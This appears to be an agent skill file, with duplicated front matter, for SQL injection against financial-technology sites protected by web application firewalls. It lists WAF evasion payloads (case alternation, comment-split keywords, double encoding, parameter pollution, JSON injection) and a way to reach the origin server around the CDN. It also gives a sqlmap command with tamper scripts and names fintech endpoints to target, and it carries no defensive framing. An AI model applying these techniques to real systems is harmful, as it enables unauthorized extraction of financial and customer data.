---
name: sqli-fintech-waf-bypass
description: SQL injection with WAF bypass techniques for fintech targets behind Cloudflare, Akamai, or custom WAFs. Use when the user mentions SQLi, WAF bypass, injection, database extraction via web.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: sqli-fintech-waf-bypass
description: SQL injection with WAF bypass techniques for fintech targets behind Cloudflare, Akamai, or custom WAFs. Use when the user mentions SQLi, WAF bypass, injection, database extraction via web.
---

# SQLi Fintech WAF Bypass

## When needed
When direct DB access isn't available and web endpoints accept user input that reaches SQL.

## WAF bypass techniques
- **Case alternation**: `SeLeCt`, `uNiOn`
- **Comments**: `UN/**/ION`, `SEL/**/ECT`
- **Encoding**: URL double-encode, Unicode
- **HTTP parameter pollution**: `id=1&id=UNION+SELECT`
- **JSON injection**: `{"id":"1 UNION SELECT 1--"}`
- **Origin discovery**: bypass CDN → hit origin IP directly

## sqlmap with WAF bypass
```bash
sqlmap -u "URL" --tamper=between,randomcase,space2comment --random-agent --delay=2
```

## Common fintech injection points
- Search/filter parameters
- Transaction ID lookups
- Report generation (date ranges)
- Export endpoints (CSV/PDF)
